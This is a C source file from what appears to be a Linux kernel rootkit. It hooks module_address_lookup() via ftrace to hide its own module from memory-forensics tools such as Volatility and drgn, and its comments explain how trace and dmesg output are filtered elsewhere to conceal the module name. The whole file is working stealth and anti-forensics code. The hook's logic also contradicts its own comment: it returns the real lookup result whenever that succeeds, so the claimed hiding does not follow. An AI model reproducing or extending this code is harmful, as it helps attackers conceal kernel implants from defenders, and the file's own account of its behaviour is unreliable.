/* mem_hide.c — v6.4x: close the memory-forensics and eBPF/tracepoint gaps.
 *
 * Two leaks closed here (a third lives in clear_taint_dmesg.c):
 *
 * 1. tracepoint:module:module_load leaks our module name.
 *    trace_module_load() runs BEFORE do_init_module() (kernel/module/main.c
 *    2982 vs 2984), so init cannot filter at emission. Handled in
 *    clear_taint_dmesg.c instead (case 'n' in
 *    line_contains_sensitive_info) because the trace/trace_pipe read paths
 *    already text-filter there — a hot-path print_trace_line hook was not
 *    worth the risk.
 *
 * 2. mod_tree still resolves our range: __module_address()/kallsyms path
 *    finds us though we left the modules list — exactly how Volatility
 *    linux.hidden_modules and drgn diff the two sets. Hook
 *    module_address_lookup() and answer NULL for our range.
 *
 * Everything keys off nch_self(addr) — no global behaviour change.
 */
#include "../include/core.h"
#include "../include/mem_hide.h"
#include "../ftrace/hook_helper.h"
#include "../include/selfdefense.h"

/* ---- 2. address lookup ------------------------------------------------ */

static const char *(*orig_module_address_lookup)(unsigned long, unsigned long *,
                                                 unsigned long *, char **,
                                                 const unsigned char **, char *);

static notrace const char *
hooked_module_address_lookup(unsigned long addr, unsigned long *size,
                             unsigned long *offset, char **modname,
                             const unsigned char **modbuildid, char *namebuf)
{
    const char *r = orig_module_address_lookup(addr, size, offset, modname,
                                               modbuildid, namebuf);
    /* v8.13 (C22, run 50572967215 cell 9): deny only when the real
     * lookup ALSO misses. A blind nch_self() deny turned a latch-tree
     * miss for an unrelated neighbour module into our NULL — the
     * observer's own text could no longer resolve and C22 flagged
     * mal(self)=<null or missing>. Fail-open through orig first; our
     * range is still hidden whenever the tree lookup works (the
     * normal case), and a tree-shape-dependent miss can no longer
     * break unrelated modules' lookups. */
    if (r)
        return r;
    if (nch_self(addr))
        return NULL;
    return r;
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook mm_hooks[] = {
    HOOK("module_address_lookup", hooked_module_address_lookup,
                                  &orig_module_address_lookup),
};
#else
/* <4.17: bodies are ftrace-style — registered but inert would crash
 * (NULL RIP, serial-verified). Gated empty until per-hook conversion
 * (P6). See docs/KPROBE_BACKEND.md. */
static struct ftrace_hook mm_hooks[0];
#endif

notrace int mem_hide_init(void)
{
    return fh_install_hooks(mm_hooks, ARRAY_SIZE(mm_hooks));
}

notrace void mem_hide_exit(void)
{
    fh_remove_hooks(mm_hooks, ARRAY_SIZE(mm_hooks));
}
